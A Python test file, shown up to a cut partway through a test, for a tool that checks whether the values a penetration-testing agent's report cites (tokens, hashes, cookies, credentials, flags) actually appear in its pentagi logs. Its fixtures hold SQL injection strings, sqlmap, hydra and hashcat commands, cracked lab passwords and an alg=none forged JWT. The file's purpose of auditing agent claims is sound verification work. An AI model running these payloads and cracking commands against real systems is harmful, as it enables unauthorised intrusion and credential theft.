"""Tests for the claims check of bin/secops-flow.py (`report` and `check-claims`): the values a flow's report cites
(JWTs, hashes, cookies, keys, credentials, flags) and the commands in its code, traced through pentagi's logs, and
how SUMMARY.md and claims-check.md show the verdicts.

Run from the repo root:  python3 -m unittest discover -s tests -v
bin/secops-flow.py needs `requests` (the host venv has it); without it these tests are skipped. No network, no
Docker. Token-shaped values are made while the tests run, from fixed seeds: none is written in this file.
"""
import base64
import calendar
import hashlib
import importlib.util
import json
import os
import random
import re
import stat
import string
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

REPO = Path(__file__).resolve().parent.parent
FLOW_PY = REPO / "bin" / "secops-flow.py"
sys.dont_write_bytecode = True   # don't leave __pycache__ in bin/
try:
    import requests  # noqa: F401
    HAVE_REQUESTS = True
except ImportError:
    HAVE_REQUESTS = False
NEEDS_REQUESTS = "requests isn't installed: run the suite with $SECOPS/venv/bin/python3"

T0 = calendar.timegm((2026, 12, 6, 12, 0, 0, 0, 0, 0))     # the flows below start at 12:00:00 UTC
ALNUM = string.ascii_letters + string.digits
LOWER = string.ascii_lowercase + string.digits


def iso(t):
    """T0 + t seconds, as pentagi writes created_at (UTC, 6-digit fraction)."""
    whole, us = divmod(round(t * 1e6), 10 ** 6)
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(T0 + whole)) + f".{us:06d}Z"


def word(seed, n=26, alphabet=LOWER):
    """n characters of alphabet made from seed: a session id, a password or a key that isn't written here."""
    d = hashlib.sha512(seed.encode()).digest() * (n // 64 + 1)
    return "".join(alphabet[b % len(alphabet)] for b in d[:n])


def digest(seed, n=32):
    """n hex digits made from seed: hash-shaped."""
    return (hashlib.sha512(seed.encode()).hexdigest() * (n // 128 + 1))[:n]


def b64u(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def jwt(payload=None, header=None, ending=43):
    """A JWT of base64url JSON; ending is its last part (the signature), or that part's length (43: HS256's)."""
    head = b64u(json.dumps(header or {"alg": "HS256", "typ": "JWT"}).encode())
    body = b64u(json.dumps(payload or {"id": 1, "role": "admin"}).encode())
    if isinstance(ending, int):
        ending = (b64u(hashlib.sha512((head + body).encode()).digest()) * 4)[:ending]
    return f"{head}.{body}.{ending}"


class Flow:
    """A flow's logs, as pentagi keeps them: the terminal's (commands, their output, the file tool's notices) and
    the message log. Times are seconds after T0; ids count up in the order rows are made."""

    def __init__(self):
        self.msgs, self.terms, self._n = [], [], 0

    def _row(self, rows, t, **kw):
        self._n += 1
        row = dict(id=self._n, created_at=iso(t), **kw)
        rows.append(row)
        return row

    def task(self, t, text):
        return self._row(self.msgs, t, type="input", message=text, thinking="", result="")

    def msg(self, t, typ, message="", result="", thinking=""):
        return self._row(self.msgs, t, type=typ, message=message, thinking=thinking, result=result)

    def run(self, t, command, output=None, box=1, cwd="/work", note=None):
        """A command the agent ran, and its output 0.5 s later. note: also the terminal tool's message row (its
        description, and the same output), 3 ms before the command, as pentagi logs it."""
        if note is not None:
            self.msg(t - 0.003, "terminal", message=note, result=output or "")
        self._row(self.terms, t, type="stdin", text=f"{cwd} $ \x1b[96m{command}\x1b[0m\r\n", container_id=box)
        if output is not None:
            self.out(t + 0.5, output, box)

    def out(self, t, text, box=1):
        self._row(self.terms, t, type="stdout", text="\x1b[92m" + text.replace("\n", "\r\n") + "\x1b[0m\r\n",
                  container_id=box)

    def write_file(self, t, path, box=1):
        """The agent's file tool writing path: its message row, and the terminal's notice."""
        self.msg(t - 0.003, "file", message=f"write {path}", result=f"Successfully wrote 120 bytes to {path}")
        self._row(self.terms, t, type="stdin", text=f"\x1b[92mFile successfully saved to {path}\x1b[0m\r\n",
                  container_id=box)

    def edit_file(self, t, path, box=1):
        """The agent's file tool changing path with a diff: its message row, and the terminal's notice."""
        notice = f"Applied 1 diff hunk(s) to {path} (60 -> 120 bytes)"
        self.msg(t - 0.003, "file", message=f"edit {path}", result=notice)
        self._row(self.terms, t, type="stdin", text=f"\x1b[92m{notice}\x1b[0m\r\n", container_id=box)

    def read_file(self, t, path, content, box=1):
        """The agent's file tool reading path: its message row, and `cat 'path'` in the terminal."""
        self.msg(t - 0.003, "file", message=f"read {path}", result=content)
        self.run(t, f"cat '{path}'", content, box)


def load_flow(secops):
    with mock.patch.dict(os.environ, {"SECOPS": str(secops), "PENTAGI_URL": "https://127.0.0.1:8443/api/v1"}):
        spec = importlib.util.spec_from_file_location("secops_flow_claims", FLOW_PY)
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
    return mod


@unittest.skipUnless(HAVE_REQUESTS, NEEDS_REQUESTS)
class ClaimsCase(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls._tmp = tempfile.TemporaryDirectory()
        cls.tmp = Path(cls._tmp.name).resolve()
        cls.secops = cls.tmp / "sec-ops"
        cls.secops.mkdir()
        cls.f = load_flow(cls.secops)

    @classmethod
    def tearDownClass(cls):
        cls._tmp.cleanup()

    def check(self, text, flow, read_ws=None, **kw):
        return self.f.check_claims(text, "`REPORT.md`", flow.msgs, flow.terms, read_ws, **kw)

    def verdict(self, text, flow, read_ws=None):
        """The verdict of the one value text cites."""
        res = self.check(text, flow, read_ws)
        self.assertEqual(len(res.values), 1, [c.shown for c, _ in res.values])
        return res.values[0][1]

    def values(self, text):
        found, _, _ = self.f._claim_values(text)
        return [(c.kind, c.shown) for c in found]

    def occurrences(self, text, flow, read_ws=None):
        """[(log, row id, class)] of the one value text cites."""
        (c,), _, _ = self.f._claim_values(text)
        occ = self.f._ClaimLogs(flow.msgs, flow.terms, read_ws).occurrences(c, time.monotonic() + 60)
        return [(e.log, e.row, cls) for e, cls, _ in occ]

    def row(self, res, shown):
        """The SUMMARY.md table row of a value."""
        rows = [x for x in res.summary if x.startswith("| `") and shown in x]
        self.assertEqual(len(rows), 1, res.summary)
        return rows[0]


class TestClaimValues(ClaimsCase):
    """What counts as a checkable value, and how many are checked."""

    def test_each_kind_is_found_in_order(self):
        tok, md5, sha1, sha256 = jwt(), digest("a", 32), digest("b", 40), digest("c", 64)
        bcrypt = "$2b$12$" + word("bc", 53, "./" + ALNUM)
        sess, key = word("sess"), "AKIA" + word("ak", 16, string.ascii_uppercase + "234567")
        bearer, flag, pw = word("bearer", 40, ALNUM), "flag{" + word("flag", 12) + "}", word("pw", 10)
        reset = word("reset", 32, ALNUM)
        text = (f"Token: {tok}\nHashes: {md5}, {sha1}, {sha256}\nbcrypt: {bcrypt}\n"
                f"Set-Cookie: PHPSESSID={sess}; path=/\nAWS key {key}\nAuthorization: Bearer {bearer}\n"
                f"Flag: {flag}\nDefault creds admin:{pw}\nReset link token {reset}\n")
        self.assertEqual(self.values(text), [
            ("JWT", tok), ("hash", md5), ("hash", sha1), ("hash", sha256), ("password hash", bcrypt),
            ("cookie or session token", f"PHPSESSID={sess}"), ("API key", key), ("API key or token", bearer),
            ("flag", flag), ("credential", f"admin / {pw}"), ("long token", reset)])
        # none of these looks like a stand-in: the fixtures below rely on that
        found, _, _ = self.f._claim_values(text)
        self.assertEqual([self.f._fake(c) for c in found], [""] * len(found))

    def test_ids_addresses_ports_urls_and_words_are_not_values(self):
        text = ("CVE-2021-41773 on 10.0.0.5:8080 and [::1]:443, http://10.0.0.5/admin/login.php?id=1, "
                "/var/www/html/index.php, GET /rest/products/search?q=apple, nmap -sV -p- 10.0.0.5, "
                "Apache/2.4.49 (Unix), use_strict_mode_for_cookies_in_php_sessions, sha256 of nothing, "
                "session_regenerate_id(true), 2026-12-06T12:00:00.123456Z")
        self.assertEqual(self.values(text), [])

    def test_a_long_token_looks_generated_digits_or_not(self):
        # a name changes case where a word starts; a generated string at about every other character
        self.assertEqual(self.values("Classes getElementsByClassName and AuthenticationControllerFactory"), [])
        tok = "".join(a + b for a, b in zip(word("lo", 11, string.ascii_lowercase),
                                            word("up", 11, string.ascii_uppercase)))
        self.assertEqual(self.values(f"reset {tok} sent"), [("long token", tok)])

    def test_credentials_in_forms_json_tables_tool_output_and_prose(self):
        p = [word(f"p{i}", 10) for i in range(6)]
        text = (f"POST login.php with username=gordonb&password={p[0]}&Login=Login\n"
                f'{{"email": "jim@shop.test", "password": "{p[1]}"}}\n'
                f"| Username | Password |\n|---|---|\n| carol | {p[2]} |\n\n"
                f"[80][http-post-form] host: 10.0.0.5   login: dave   password: {p[3]}\n"
                f"curl -u erin:{p[4]} http://10.0.0.5/\n"
                f"Logged in as frank / {p[5]}.\n")
        self.assertEqual([s for k, s in self.values(text)], [
            f"gordonb / {p[0]}", f"jim@shop.test / {p[1]}", f"carol / {p[2]}", f"dave / {p[3]}",
            f"erin / {p[4]}", f"frank / {p[5]}"])

    def test_a_cell_that_says_there_is_no_password_is_none(self):
        # a hash the report says wasn't cracked is no claim of a password
        text = ("| User | Password | Notes |\n|---|---|---|\n| admin | password | cracked |\n| gordonb | N/A | not cracked |\n"
                "| pablo | unknown | |\n| smithy | ******** | hidden |\n| leet | --- | |\n| bob | (none) | |\n")
        self.assertEqual(self.values(text), [("credential", "admin / password")])

    def test_paths_options_labels_and_ports_are_not_credentials(self):
        # from a real report: "Login=Submit" then -c /tmp/...; and the label of a pair is not its user
        text = ('curl -X POST -d "user=x&Login=Submit" -c /tmp/dvwa_cookies.txt http://10.0.0.5/login.php\n'
                "The login page: user_token=abc\nCredentials: see the vault.\nDefault port 10.0.0.5:8080\n"
                "Log in via http://10.0.0.5:3000/ as usual\n| Username | Password (MD5 hash) |\n|---|---|\n"
                f"| admin | {digest('md5', 32)} |\n")
        self.assertEqual(self.values(text), [("hash", digest("md5", 32))])
        pw = word("label", 10)
        self.assertEqual(self.values(f"The task's credentials: admin / {pw}"), [("credential", f"admin / {pw}")])

    def test_a_value_is_listed_once_and_a_shortened_copy_is_the_whole_one(self):
        h, tok = digest("once", 64), word("long", 40, ALNUM)
        text = f"{h}\nagain {h.upper()}\nshortened {tok[:24]}... in full {tok}\n"
        self.assertEqual(self.values(text), [("hash", h), ("long token", tok)])

    def test_the_cap_counts_the_rest(self):
        hashes = [digest(f"cap{i}") for i in range(7)]
        with mock.patch.object(self.f, "CLAIM_MAX", 3):
            found, more, too_long = self.f._claim_values("\n".join(hashes + hashes))
            res = self.f.check_claims("\n".join(hashes), "`REPORT.md`", [], [])
        self.assertEqual(([c.shown for c in found], more, too_long), (hashes[:3], 4, 0))
        self.assertEqual(res.tally, "7 of 7 values flagged (3 not in logs, 4 past the first 3); no commands")
        self.assertEqual(res.flagged, 7)                    # 3 not in logs, 4 not checked
        # counted up to CLAIM_COUNT_MAX: past it, the tally says "at least"
        with mock.patch.object(self.f, "CLAIM_MAX", 1), mock.patch.object(self.f, "CLAIM_COUNT_MAX", 2):
            res = self.f.check_claims("\n".join(hashes), "`REPORT.md`", [], [])
        self.assertEqual(res.tally, "at least 3 values flagged (1 not in logs, at least 2 past the first 1); "
                                    "no commands")

    def test_a_value_too_long_to_check_is_counted_and_flagged(self):
        text = "Admin JWT: " + jwt({"blob": word("big", 64) * 100}, ending="SIGNATURE")
        found, more, too_long = self.f._claim_values(text)
        self.assertEqual((found, more, too_long), ([], 0, 1))
        res = self.f.check_claims(text, "`REPORT.md`", [], [])
        self.assertEqual(res.tally, "1 of 1 values flagged (1 over 4096 characters); no commands")
        self.assertEqual(res.flagged, 1)                    # nothing shows it's backed, as past the cap

    def test_requests_hosts_numbers_and_payloads_are_not_credentials(self):
        for text in ("Login form: POST /login.php", "| SQLi (Login Bypass) | Juice Shop | `POST /admin` |",
                     "logged in via ssh root@10.0.0.5:2222", "login response time 120ms / 300ms",
                     "default timeout 30s / 60s", "Account lockout: 5 / 15min",
                     "Logged in as admin / %27+OR+%271%27%3D%271",
                     "POST /login with username=admin&password=%27+OR+%271%27%3D%271&Login=Login"):
            with self.subTest(text=text):
                self.assertEqual(self.values(text), [])
        pw = word("pair", 10)
        for text in (f"Default creds admin:{pw}", f"Logged in as admin / {pw}", f"Logged in as admin/{pw}"):
            with self.subTest(text=text):
                self.assertEqual(self.values(text), [("credential", f"admin / {pw}")])

    def test_url_encoded_and_escaped_text_is_no_token(self):
        for text in ("GET /?id=1%27+UNION+SELECT+user,password+FROM+users--+", "\\x20SPDX-License-Identifier\\x20",
                     "payload 27+UNION+SELECT+CONCAT"):
            with self.subTest(text=text):
                self.assertEqual(self.values(text), [])


class TestPlaceholders(ClaimsCase):
    """Values that look like stand-ins are flagged whatever the logs say."""

    def why(self, text, flow=None):
        res = self.check(text, flow or Flow())
        self.assertEqual([v for _, v in res.values], [self.f.V_FAKE], text)
        return res.detail

    def test_tells(self):
        real = word("real", 32, ALNUM)
        for text, tell in ((f"session {real[:22]}... (cut)", "the report shortens it"),
                           (f"api_key={real[:10]}EXAMPLE{real[10:16]}", "it has `EXAMPLE`"),
                           ("PHPSESSID=REDACTED_REDACTED", "it has `REDACTED`"),
                           ("Authorization: Bearer <token>", "it has `<token>`"),
                           ("=".join(("api_key", "your_" + real[:16])), "it has `your_`"),
                           ("default creds admin:changeme", "it has `changeme`"),
                           (f"access_token: {real[:6]}xxxx{real[6:16]}", "it has xxx"),
                           (f"Cookie: sid={real[:4]}12345678{real[4:8]}", "a run like 123456 or abcdef"),
                           (f"Cookie: sid={real[:4]}{'z' * 9}{real[4:8]}", "one character 8 or more times")):
            with self.subTest(tell=tell):
                self.assertIn(tell, self.why(text))

    def test_jwts_that_no_server_issued(self):
        for tok, tell in ((jwt(ending="SIGNATURE"), "`HS256` signatures are 43 characters, this one 9"),
                          (jwt(ending=20), "`HS256` signatures are 43 characters, this one 20"),
                          (jwt(header={"alg": "RS256"}, ending=100), "at least 171 characters, this one 100"),
                          (jwt(header={"alg": "HS999"}, ending=20), "its signature is 20 characters, shorter"),
                          (jwt(header={"typ": "JWT"}), "its header names no alg"),
                          (b64u(b'{"alg": broken') + "." + b64u(b'{"a":1}') + "." + "s" * 43,
                           "its header isn't base64url JSON"),
                          (jwt().split(".")[0] + "." + b64u(b"plain text") + "." + "s" * 43,
                           "its payload isn't base64url JSON"),
                          (jwt({"sub": "1234567890", "name": "John Doe", "iat": 1516239022}),
                           "it is the jwt.io example token")):
            with self.subTest(tell=tell):
                self.assertIn(tell, self.why(f"token: {tok}"))
        # signed with no algorithm on purpose (an alg=none forgery) is a finding, not a stand-in
        none = jwt(header={"alg": "none"}, ending="")
        self.assertEqual(self.verdict(f"forged: {none}", Flow()), self.f.V_NONE)
        self.assertEqual(self.verdict(f"token: {jwt(header={'alg': 'RS256'}, ending=342)}", Flow()), self.f.V_NONE)

    def test_encrypted_and_ed448_tokens_are_real(self):
        # a JWE (five parts, encrypted: no payload to read) and an Ed448 EdDSA signature (152 characters)
        jwe = ".".join([b64u(json.dumps({"alg": "RSA-OAEP", "enc": "A256GCM"}).encode()), word("k", 342, ALNUM),
                        word("iv", 16, ALNUM), word("ct", 100, ALNUM), word("tag", 22, ALNUM)])
        ed448 = jwt(header={"alg": "EdDSA", "crv": "Ed448"}, ending=152)
        for tok in (jwe, ed448):
            fl = Flow()
            fl.run(10, "curl -s http://10.0.0.5/api/token", f"token: {tok}")
            with self.subTest(tok=tok[:20]):
                self.assertEqual(self.values(f"token: {tok}"), [("JWT", tok)])
                self.assertEqual(self.verdict(f"token: {tok}", fl), self.f.V_OUTPUT)
        self.assertIn("signatures are 86 or 152 characters, this one 43",
                      self.why(f"token: {jwt(header={'alg': 'EdDSA'})}"))

    def test_the_logs_are_named_too(self):
        fl = Flow()
        tok = jwt(ending="SIGNATURE")
        fl.run(10, f"curl -H 'Authorization: Bearer {tok}' http://10.0.0.5/api", "401")
        self.assertIn("(by the logs alone: agent-authored only)", self.why(f"admin JWT: {tok}", fl))

    def test_a_weak_password_the_task_or_a_tool_shows_is_real(self):
        fl = Flow()
        fl.task(0, "Lab login admin / changeme")
        self.assertEqual(self.verdict("Logged in as admin / changeme", fl), self.f.V_TASK)
        fl = Flow()
        fl.run(10, "hydra -l root -P top.txt ssh://10.0.0.5", "[22][ssh] host: 10.0.0.5   login: root   "
                                                                "password: changeme")
        self.assertEqual(self.verdict("Default creds root:changeme", fl), self.f.V_OUTPUT)
        self.assertEqual(self.verdict("Default creds root:changeme", Flow()), self.f.V_FAKE)


class TestVerdicts(ClaimsCase):
    """Each verdict, from logs built the way pentagi writes them."""

    def test_in_command_output(self):
        sess, fl = word("s1"), Flow()
        fl.task(0, "Test 10.0.0.5")
        fl.run(10, "curl -si http://10.0.0.5/login.php", f"HTTP/1.1 200 OK\nSet-Cookie: PHPSESSID={sess}; path=/",
               note="fetch the login page")
        fl.run(20, f"curl -b 'PHPSESSID={sess}' http://10.0.0.5/index.php", "welcome", note="use the session")
        res = self.check(f"Session: `PHPSESSID={sess}`", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_OUTPUT])
        # first seen: the tool call's result, logged 3 ms before its command
        self.assertTrue(self.row(res, sess).endswith("| in command output | 12:00:09 msglogs 2, terminal result |"),
                        self.row(res, sess))
        self.assertEqual(res.tally, "0 of 1 values flagged (1 in output); no commands")
        self.assertEqual(res.flagged, 0)

    def test_given_in_the_task(self):
        pw, fl = word("t2", 10), Flow()
        fl.task(0, f"Targets: 10.0.0.5 (login admin / {pw})")
        fl.run(10, f"curl -d 'username=admin&password={pw}' http://10.0.0.5/login", "302 Found")
        self.assertEqual(self.verdict(f"Logged in with admin / {pw}", fl), self.f.V_TASK)

    def test_typed_first_echoed_later(self):
        key, fl = word("t3", 32, ALNUM), Flow()
        fl.run(10, f"export API_TOKEN={key}", "")
        fl.run(20, "env | grep API", f"API_TOKEN={key}")           # output that only gives the value back
        res = self.check(f"access_token: {key}", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_FIRST])
        self.assertIn("the agent had it at 12:00:10, a command's output first at 12:00:20", res.detail)
        self.assertEqual(res.flagged, 1)

    def test_cat_of_its_own_report_is_agent_authored(self):
        h, fl = digest("adminhash"), Flow()
        fl.msg(5, "thoughts", result=f"the admin hash is {h}")      # written later than its time says
        fl.write_file(10, "/workspace/REPORT.md")
        fl.read_file(20, "/workspace/REPORT.md", f"# Report\nadmin {h}\n")
        fl.run(30, "cat REPORT.md | head", f"# Report\nadmin {h}\n", cwd="/workspace")
        fl.run(40, "grep -rn admin .", f"./REPORT.md:2:admin {h}", cwd="/workspace")
        res = self.check(f"| admin | {h} |", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_AGENT])
        self.assertIn("| agent-authored only | 12:00:05 msglogs 1, thoughts result |", self.row(res, h))
        self.assertEqual([cls for _, _, cls in self.occurrences(h, fl)], ["late"] + ["agent"] * 4)
        self.assertIn("(output that shows REPORT.md)  [agent]", res.detail)
        self.assertIn("(output that shows REPORT.md (grep names it before the line))  [agent]", res.detail)
        self.assertIn("[agent, undated]", res.detail)
        self.assertIn("[agent, undated] the agent's thoughts, report and done text", res.detail)   # the tags legend

    def test_echo_and_redirects_are_agent_authored(self):
        tok, fl = word("t5", 30, ALNUM), Flow()
        fl.run(10, f"echo {tok}", tok)
        fl.run(20, f"printf '%s' {tok} > /tmp/t.txt", "")
        fl.run(30, "cat /tmp/t.txt", tok)
        fl.run(40, f"python3 -c \"open('/tmp/u.txt','w').write('{tok}')\"", "")
        fl.run(50, "cat /tmp/u.txt", tok)
        self.assertEqual(self.verdict(f"Reset token {tok}", fl), self.f.V_AGENT)
        self.assertEqual([cls for _, _, cls in self.occurrences(tok, fl)], ["agent"] * 6)

    def test_a_file_the_file_tool_wrote_is_read_from_the_report(self):
        tok = word("t6", 30, ALNUM)
        fl = Flow()
        fl.write_file(10, "/workspace/notes.txt")
        fl.run(20, "cat /workspace/notes.txt", f"token {tok}")
        for copy, verdict in ((f"token {tok}".encode(), self.f.V_AGENT),     # the agent's file holds it
                              (b"something else", self.f.V_OUTPUT),          # what was shown came from elsewhere
                              (None, self.f.V_AGENT)):                       # not copied: assume it's the agent's
            with self.subTest(copy=copy):
                read = {"/workspace/notes.txt": copy}.get
                self.assertEqual(self.verdict(f"Reset token {tok}", fl, read), verdict)

    def test_search_and_memory_results(self):
        pw, fl = word("t7", 12), Flow()
        fl.msg(10, "search", message="default password acme router", result=f"The default login is admin / {pw}")
        self.assertEqual(self.verdict(f"Default creds admin / {pw}", fl), self.f.V_SEARCH)
        fl.msg(5, "terminal", message=f"try admin / {pw} on the router")     # the agent had it before the search
        res = self.check(f"Default creds admin / {pw}", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_AGENT])
        self.assertIn("search results have it too, but only after the agent wrote it", res.detail)

    def test_not_in_logs(self):
        fl = Flow()
        fl.run(10, "curl -s http://10.0.0.5/flag", "nothing here")
        res = self.check("Flag: flag{n0t_1n_th3_l0gs}", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_NONE])
        self.assertTrue(self.row(res, "flag{").endswith("| not in logs | - |"))
        self.assertIn("In no log row.", res.detail)

    def test_notes_logged_before_they_were_written_dont_come_first(self):
        # pentagi dates a thoughts or report message when the step starts; its text is written at the end
        tok, fl = word("t9", 30, ALNUM), Flow()
        fl.msg(1, "thoughts", result=f"got the key {tok}")
        fl.run(5, "curl -s http://10.0.0.5/key", f"key={tok}")
        self.assertEqual(self.verdict(f"Key: {tok}", fl), self.f.V_OUTPUT)

    def test_rows_in_any_order_and_odd_rows(self):
        sess, h, tok, pw = word("o1"), digest("o2"), word("o3", 30, ALNUM), word("o4", 10)
        fl = Flow()
        fl.task(0, f"login admin / {pw}")
        fl.run(10, "curl -si http://10.0.0.5/", f"Set-Cookie: PHPSESSID={sess}", note="get a session")
        fl.run(20, f"echo {h}", h)
        fl.write_file(30, "/workspace/REPORT.md")
        fl.run(40, "cat /workspace/REPORT.md", tok)
        text = f"PHPSESSID={sess}\n{h}\nReset token {tok}\nlogin admin / {pw}\nflag{{n0pe}}\n"
        want = self.check(text, fl).summary
        for seed in range(3):
            shuffled = Flow()
            shuffled.msgs, shuffled.terms = list(fl.msgs), list(fl.terms)
            random.Random(seed).shuffle(shuffled.msgs)
            random.Random(seed).shuffle(shuffled.terms)
            shuffled.msgs += ["not a row", None, {"id": "x", "type": None, "created_at": "yesterday"},
                              {"type": "search", "result": 7, "created_at": "2026-13-45T99:99:99Z"},
                              {"type": "terminal", "result": "", "created_at": "0000-01-01T00:00:00Z"}]
            shuffled.terms += [{"type": "stdout"}, {"text": None, "created_at": None}, 12]
            with self.subTest(seed=seed):
                self.assertEqual(self.check(text, shuffled).summary, want)

    def test_output_goes_with_the_command_of_its_own_terminal(self):
        tok, fl = word("t11", 30, ALNUM), Flow()
        fl.run(10, "curl -s http://10.0.0.5/api/key", box=2)                  # its output comes at 30
        fl.write_file(15, "/workspace/REPORT.md")
        fl.run(20, "cat /workspace/REPORT.md", "# Report", box=1)
        fl.out(30, f"key: {tok}", box=2)
        self.assertEqual(self.verdict(f"Key: {tok}", fl), self.f.V_OUTPUT)

    def test_tool_call_rows_go_with_their_commands(self):
        tok, fl = word("t12", 30, ALNUM), Flow()
        fl.run(10, f"echo {tok}", tok, note="print it")
        self.assertEqual(self.occurrences(tok, fl), [("msglogs", "1", "agent"), ("termlogs", "2", "agent"),
                                                     ("termlogs", "3", "agent")])
        # Without the terminal's log the tool call's own row decides: its description, then its output.
        only = Flow()
        only.msgs = fl.msgs
        res = self.check(f"Key: {tok}", only)
        self.assertEqual([v for _, v in res.values], [self.f.V_OUTPUT])
        self.assertIn("its command isn't in termlogs", res.detail)
        only.msgs[0]["message"] = "print what REPORT.md says"
        self.assertEqual(self.verdict(f"Key: {tok}", only), self.f.V_AGENT)

    def test_a_credential_needs_its_user_and_password_together(self):
        pw, fl = word("t13", 10), Flow()
        fl.run(10, "cat /etc/hosts", f"10.0.0.5 {pw}")                         # the password alone
        fl.run(20, "hydra -l admin -P words.txt 10.0.0.5 http-get /",
               f"[80][http-get] host: 10.0.0.5   login: admin   password: {pw}")
        res = self.check(f"Valid login admin / {pw}", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_OUTPUT])
        self.assertIn("| 12:00:20 termlogs 4, command output |", self.row(res, pw))

    def test_credentials_in_the_formats_tools_print(self):
        pw = word("t14", 10)
        for out, user in ((f"user\tpassword\nadmin\t{pw}", "admin"),                    # mysql -e, tab-separated
                          (f"Discovered credentials on ssh://10.0.0.5:22 'root' '{pw}'", "root"),     # ncrack
                          (f"{pw}           (gordonb)", "gordonb"),                       # john
                          (f"| 2  | gordonb  | {pw} |", "gordonb")):                    # sqlmap's dump
            fl = Flow()
            fl.run(10, "a tool", out)
            with self.subTest(out=out):
                self.assertEqual(self.verdict(f"Valid login {user} / {pw}", fl), self.f.V_OUTPUT)
        # hashcat --show prints the hash and the password, no user: the pair is the agent's
        fl = Flow()
        fl.run(10, "hashcat -m 0 hashes.txt --show", f"{digest('t14')}:{pw}")
        res = self.check(f"Valid login gordonb / {pw}", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_HALF])
        self.assertIn("(the password, not with this user)  [out, password only]", res.detail)
        self.assertEqual(res.flagged, 1)

    def test_a_password_a_cracker_or_sqlmap_cracked_counts_whatever_the_word(self):
        # output that only says "password" or "letmein" doesn't show a password; a cracker's or sqlmap's does
        users = [("admin", "password"), ("gordonb", "abc123"), ("pablo", "letmein"), ("smithy", "password")]
        md5 = {p: hashlib.md5(p.encode()).hexdigest() for _, p in users}
        dump = "| user_id | user    | password |\n" + "".join(
            f"| {i} | {u:<7} | {md5[p]} ({p}) |\n" for i, (u, p) in enumerate(users, 1))      # sqlmap's dump
        fl = Flow()
        fl.task(0, "Targets: 10.0.0.5 (DVWA, login admin / password).")
        fl.run(10, "sqlmap -u 'http://10.0.0.5/sqli/?id=1&Submit=Submit' -T users --dump --batch", dump)
        fl.msg(20, "thoughts", message="Cracked: " + ", ".join(f"{u}:{p}" for u, p in users))
        res = self.check("| Username | Password |\n|---|---|\n" + "".join(f"| {u} | {p} |\n" for u, p in users), fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_TASK] + [self.f.V_OUTPUT] * 3)
        h = md5["letmein"]
        for out, verdict in (
                ("[12:00:01] [INFO] cracked password 'letmein' for user 'pablo'", self.f.V_OUTPUT),
                (f"[12:00:01] [INFO] resuming password 'letmein' for hash '{h}' for user 'pablo'", self.f.V_OUTPUT),
                (f"[12:00:01] [INFO] cracked password 'letmein' for hash '{h}'", self.f.V_HALF),
                (f"{h}:letmein", self.f.V_HALF),                                    # hashcat --show
                (f"pablo:{h}:letmein", self.f.V_OUTPUT),                            # ... with --username
                ("?:letmein\n\n1 password hash cracked, 0 left", self.f.V_HALF),    # john --show, no users
                ("letmein:x:1001:1001::/home/letmein:/bin/sh\n<label>letmein</label>\nuser:letmein",
                 self.f.V_AGENT)):                                                  # the word, not cracked
            fl = Flow()
            fl.run(10, "a cracker", out)
            fl.msg(20, "thoughts", message="cracked pablo:letmein")
            with self.subTest(out=out):
                self.assertEqual(self.verdict("Valid login pablo / letmein", fl), verdict)

    def test_only_files_written_before_the_command_count(self):
        flag, fl = "flag{" + word("t15", 12) + "}", Flow()
        fl.run(20, "grep -rn 'flag{' /workspace", f"/workspace/app/config.py:3:FLAG = '{flag}'")
        fl.write_file(60, "/workspace/REPORT.md")                     # after the grep: it can't have shown it
        self.assertEqual(self.verdict(f"Flag: {flag}", fl), self.f.V_OUTPUT)

    def test_grep_names_the_file_each_line_comes_from(self):
        tok = word("t16", 30, ALNUM)
        for line, verdict in ((f"/workspace/app/config.py:3:token={tok}", self.f.V_OUTPUT),
                              (f"/workspace/notes.txt:1:token={tok}", self.f.V_AGENT)):
            for cmd in ("grep -rn token /workspace", "grep -rn token /workspace | tee /tmp/hits.txt"):
                fl = Flow()
                fl.write_file(10, "/workspace/notes.txt")
                fl.run(20, cmd, line)
                with self.subTest(line=line, cmd=cmd):
                    # the agent's notes hold the token too: grep says which file the line came from
                    notes = {"/workspace/notes.txt": f"token={tok}".encode()}
                    self.assertEqual(self.verdict(f"Token {tok}", fl, notes.get), verdict)

    def test_a_folder_read_counts_only_the_agents_files_known_to_hold_it(self):
        tok = word("t17", 30, ALNUM)
        for copy, verdict in ((f"token={tok}".encode(), self.f.V_AGENT),     # its notes hold it: they may be it
                              (b"something else", self.f.V_OUTPUT),
                              (None, self.f.V_OUTPUT)):                     # not copied: a folder holds much else
            fl = Flow()
            fl.write_file(10, "/workspace/notes.txt")
            fl.run(20, "find /workspace -name '*.txt' -exec cat {} \\;", f"token={tok}")
            with self.subTest(copy=copy):
                self.assertEqual(self.verdict(f"Token {tok}", fl, {"/workspace/notes.txt": copy}.get), verdict)

    def test_words_in_strings_comments_and_options_are_not_commands_or_files(self):
        h = digest("t18")
        fl = Flow()
        fl.write_file(5, "/NMAP_SCAN_REPORT.md")
        fl.write_file(6, "/workspace/REPORT.md")
        fl.write_file(7, "/tmp/req.txt")
        # a script in quotes that says "find" and "<br />"; an input file named to a tool (sqlmap -r); find -r
        fl.run(20, "curl -s 'http://10.0.0.5/sqli/?id=1&Submit=Submit' | python3 -c \"import re,sys\n"
                   "# Let's find them between <br /> tags\nprint(sys.stdin.read())\"",
               f"First name: admin<br />Surname: {h}", note="extract the users")
        fl.run(30, "sqlmap -r /tmp/req.txt --dump --batch", f"| admin | {h} |")
        fl.run(40, "nikto -Format txt -h 10.0.0.5 # / find", h)
        self.assertEqual(self.verdict(f"| admin | {h} |", fl), self.f.V_OUTPUT)
        self.assertEqual([cls for _, _, cls in self.occurrences(h, fl)], ["out"] * 4)

    def test_a_script_the_agent_wrote_counts_when_it_holds_the_value(self):
        tok = word("t19", 30, ALNUM)
        for copy, verdict in ((f"print('{tok}')".encode(), self.f.V_AGENT),
                              (b"import requests; print(requests.get(URL).text)", self.f.V_OUTPUT),
                              (None, self.f.V_OUTPUT)):
            fl = Flow()
